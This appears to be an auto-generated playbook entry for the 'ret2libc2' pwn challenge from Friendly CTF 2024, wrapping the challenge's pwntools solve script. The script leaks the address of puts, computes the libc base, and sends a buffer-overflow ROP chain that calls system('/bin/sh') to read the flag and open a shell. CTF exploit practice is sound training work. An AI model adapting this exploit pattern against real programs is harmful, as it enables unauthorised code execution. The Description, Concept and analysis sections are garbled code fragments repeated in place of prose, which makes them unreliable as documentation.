# ret2libc2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-19EB7D9A3652E7DC`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/ret2libc2/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2libc2/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

p=remote("localhost",10001) manually automated puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset system=libc.symbols["system"]

## Concept

p=remote("localhost",10001) manually automated puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset system=libc.symbols["system"]

## Objective

Use the documented ret2libc2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- ret2libc2
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

p=remote("localhost",10001) manually automated puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset system=libc.symbols["system"]

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ret2libc2

Run the documented ret2libc2 script with challenge-specific values.

```python
from pwn import *

#p=remote("localhost",10001)
p=process("./main")

p.recvuntil("address of puts in libc : ")
leak=p.recvline()[:-1]  # remove newline
puts_address=int(leak,16)

#manually
puts_offset=0x77640  # take this from 'gdb libc.so.6' (simplest way)
libc_base=puts_address-puts_offset
system=0x000000000004dab0 # get from the one_gadget tool 
system=libc_base+0x000000000004dab0

#automated
#puts_offset=libc.symbols["puts"] 
#libc.address=puts_address-puts_offset
#system=libc.symbols["system"]

rdi=0x401316  # get from 'ropper -f main'
binsh=0x404038 # search it in gdb
ret=0x0000000000401488

p.sendline(b"a"*0x20+p64(0x0000000000404800)+p64(ret)+p64(rdi)+p64(binsh)+p64(system)) # one_gadgets dont always work

p.sendline("cat flag.txt")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/ret2libc2/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2libc2/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
